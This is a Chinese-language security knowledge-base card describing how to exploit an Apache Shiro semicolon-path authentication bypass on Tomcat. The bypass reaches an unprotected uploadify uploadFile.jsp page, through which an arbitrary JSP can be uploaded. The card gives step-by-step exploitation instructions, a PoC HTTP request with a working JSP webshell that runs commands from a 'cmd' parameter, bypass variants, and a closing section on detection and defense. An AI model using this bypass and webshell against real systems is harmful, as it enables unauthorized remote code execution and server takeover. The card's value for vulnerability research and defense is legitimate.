---
id: shiro-semicolon-bypass-uploadify-uploadfile-jsp-webshell
title: Shiro 分号路径绕过访问 uploadify uploadFile.jsp：uploadPath 走查询参数 + multipart 任意 JSP 上传 getshell
type: scenario
domain: web
path: web/java/framework/shiro
technique: shiro-semicolon-path-bypass-uploadify-arbitrary-jsp-upload
tags:
- java
- shiro
- auth-bypass
- path-normalization
- tomcat
- semicolon
- uploadify
- arbitrary-file-upload
- jsp-webshell
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V981
  verified_at: '2026-11-20T23:59:55+08:00'
  notes: 已对照原文全文核对（本篇 0 张本地图，正文 7 张 cnblogs 外链按不访问外链策略未读，文字足以判定）：Shiro 分号路径 /;a/plugins/uploadify/uploadFile.jsp 由 302 变 200、uploadPath 必须放查询串、multipart imgFile 上传 JSP 的主链与原文一致。发现并修正卡片两处细节：原文源码在未传 fileNmae 时把 name 改写为时间戳+随机数再写盘并回显，卡片原先写访问 2204249.jsp 有误，已改为按响应回显文件名访问；multipart 里 uploadPath 取不到时 savePath 落 realPath+null 的 null/ 子目录，已按源码修正表述。修正后与原文一致；未执行文中命令、未访问目标与外链。
url: /docs/web/java/framework/shiro/shiro-semicolon-bypass-uploadify-uploadfile-jsp-webshell/
draft: false
kb_aliases:
- /;a/ 绕过 Shiro
- uploadFile.jsp 任意文件上传
- uploadify 上传 getshell
- uploadPath 查询参数
- fileNmae 参数
- Shiro 权限绕过实战
---

## 一句话结论

当 Shiro 用原始 URI 匹配 filterChain、而 Tomcat 在路由前把路径段里的 `;参数` 丢弃时，访问 `/;a/plugins/uploadify/uploadFile.jsp` 不会命中 Shiro 对 `/plugins/**` 的登录拦截（状态码从 302 变 200），Tomcat 却把请求实际路由到受保护的 `uploadFile.jsp`；该 JSP 用 `request.getParameter("uploadPath")` 决定保存目录、用上传文件原始后缀保存且无类型/后缀校验，攻击者把 `uploadPath` 放在查询串、multipart 里提交 `imgFile` 文件名 `xxx.jsp` 即可在 Web 目录写入 JSP webshell。

## 原理

- **鉴权路径与实际路由不一致**：Tomcat 的 `CoyoteAdapter` 在路由前调用 `parsePathParameters()`，把每个路径段中的 `;参数`（如 `;a`）丢弃再 `normalize()`；而 Shiro 的 filterChain 判断使用 `getRequestURI`/`getPathWithinApplication` 得到的原始路径 `/;a/plugins/uploadify/uploadFile.jsp`，不匹配 `/plugins/**` 的受保护链，落到 anon 放行。于是同一个请求“对 Shiro 是匿名路径、对 Tomcat 是受保护 JSP”（与 [[web-java-component-tomcat-coyoteadapter-semicolon-normalize-parser-differential]] 中的 `/;/admin` 属同一解析差异）。
- **uploadFile.jsp 的上传逻辑**：源码中 `savePath = servletContext.getRealPath("") + request.getParameter("uploadPath")`，目录不存在则 `mkdirs()`；`ServletFileUpload.parseRequest` 遍历 multipart 文件项，`name = item.getName()`，`extName` 取最后一个点后的后缀。未传 `fileNmae` 时会进入 do-while 把 `name` 改写为 `yyyyMMddhhmmss`+5 位随机数，最终 `File saveFile = new File(savePath + name + extName); item.write(saveFile);` 并回显 `name+extName`，即实际保存为随机基名 + 攻击者后缀；传 `fileNmae` 时它只用于构造一个未被写出的 `file` 变量，写出名仍是 multipart 原始名 + 后缀。全程无后缀白名单、无内容检测，保存目录来自 `uploadPath`。
- **为什么 uploadPath 必须放查询串**：`ServletFileUpload.parseRequest(request)` 会消费 multipart 请求体，JSP 里用 `request.getParameter("uploadPath")` 读不到 multipart 表单字段（Servlet 规范下 multipart 参数需 `@MultipartConfig`/容器解析支持）；把 `uploadPath=/plugins/uploadify/` 放在 URL 查询串里才能被 `getParameter` 读到。原文第一次把参数放在 multipart 里，`getParameter` 取到 null，`savePath` 变成 `realPath + "null"`，文件上传成功但落在 Web 根下的 `null/` 目录而不是预期子目录，导致“找不到文件”；改成查询串后即落到 `/plugins/uploadify/`。
- **为什么 uploadPath 能控制目录**：`getRealPath("")` 为 Web 应用根，`uploadPath` 直接字符串拼接，攻击者可以指定（或借助 `../`/绝对路径）落点；只要目录在容器可解析 JSP 的位置，上传的 `.jsp` 就可被访问执行。
- **利用前提**：目标存在该 uploadify 上传页且它被 Shiro 保护；Shiro/Tomcat 组合存在分号路径解析差异（未对 URI 规范化后再鉴权）；上传目录在 Web 根下且容器解析 JSP。

## 触发条件

- Java Web 应用使用 Shiro 做鉴权，filterChain 按原始 URI 匹配，且 Tomcat 版本/配置会丢弃 `;` 路径参数（未在 Shiro 侧做规范化）。
- 存在 `plugins/uploadify/uploadFile.jsp`（某 admin 框架自带）且被 Shiro 登录拦截；未登录访问返回 302。
- uploadFile.jsp 的上传逻辑无后缀/内容校验，上传目录位于 Web 应用内且容器执行 JSP。
- 攻击者能发送带 `;` 的路径与 multipart 请求（普通 HTTP 客户端即可）。

## 利用步骤

1. 确认目标为 Shiro + Tomcat；访问 `plugins/uploadify/uploadFile.jsp` 被 302 到登录页。
2. 在路径前加分号参数：`/;a/plugins/uploadify/uploadFile.jsp`，状态码变为 200，页面/接口可达。
3. 构造 multipart 上传：URL 带 `?uploadPath=/plugins/uploadify/`，文件字段名 `imgFile`，文件名 `2204249.jsp`，内容为 JSP webshell；`uploadPath` 不要放 multipart 字段。
4. 响应回显实际保存的文件名（未传 `fileNmae` 时为时间戳+随机数+`.jsp`）；访问 `/plugins/uploadify/<回显文件名>` 连接 webshell。
5. 若目标源码版本不同、`fileNmae` 参与最终命名，按实际源码调整；若 `uploadPath` 被过滤，尝试 `../` 或其它可写子目录。

## PoC

```http
GET /;a/plugins/uploadify/uploadFile.jsp HTTP/1.1
Host: target
```

```http
POST /;a/plugins/uploadify/uploadFile.jsp?uploadPath=/plugins/uploadify/ HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryQDeBiVqfe6p3FMnJ
Content-Length: <len>

------WebKitFormBoundaryQDeBiVqfe6p3FMnJ
Content-Disposition: form-data; name="imgFile"; filename="2204249.jsp"
Content-Type: image/jpeg

<%@ page import="java.util.*,java.io.*"%><% if(request.getParameter("cmd")!=null){ Process p=Runtime.getRuntime().exec(request.getParameter("cmd")); BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream())); String l; while((l=br.readLine())!=null){out.println(l);} } %>
------WebKitFormBoundaryQDeBiVqfe6p3FMnJ--
```

上传后按响应回显的文件名访问 `http://target/plugins/uploadify/<回显文件名>?cmd=id`（未传 `fileNmae` 时保存名为时间戳+随机数+`.jsp`，不是 multipart 中的 `2204249.jsp`）。

## 变体与关联

- **分号绕过变体**：`/;a/`、`/;/`、`/xxx/..;/` 等不同前缀/段内分号，取决于 Shiro 匹配规则与 Tomcat 规范化行为；本质都是“鉴权看原始 URI、路由看去参数后的路径”。
- **Shiro 其它鉴权绕过**：静态后缀 anon 规则 + Spring MVC 路径参数（[[web-java-framework-shiro-static-suffix-anon-pathvariable-bypass]]）；CVE-2020-1957/11989 类的 `..;/` 路径穿越。本卡差异在于绕过后的 sink 是 uploadify 上传页。
- **上传点变体**：同类 uploadify `uploadFile.jsp` 常见参数为 `uploadPath`/`fileNmae`/`imgFile`；若文件名字段被改，按源码调整字段名；若 JSP 不解析，可尝试其它可执行后缀或配合文件包含。
- **组合**：Shiro 反序列化（rememberMe）未修时可直接 RCE；本卡适用于反序列化已修但权限绕过未修的目标。

## 检测与防御

- Shiro 侧对请求 URI 先做规范化（解码、去除 `;` 参数、normalize `../`）再匹配 filterChain；升级到修复版本或自定义 PathMatchingFilter 使用规范化路径。
- Tomcat/网关层拒绝路径中出现 `;` 参数（或用 `useSemicolonDelimiter=false` 并统一解析），保证鉴权与路由看到同一路径。
- 删除/禁用 `plugins/uploadify/uploadFile.jsp` 等示例上传页；上传功能做后缀白名单、内容检测、随机文件名，并把上传目录放到 Web 根之外（不可解析 JSP）。
- WAF/日志监控 `/;` 前缀导致的 302→200 变化、multipart 上传 `.jsp` 与访问新 JSP 文件的行为。
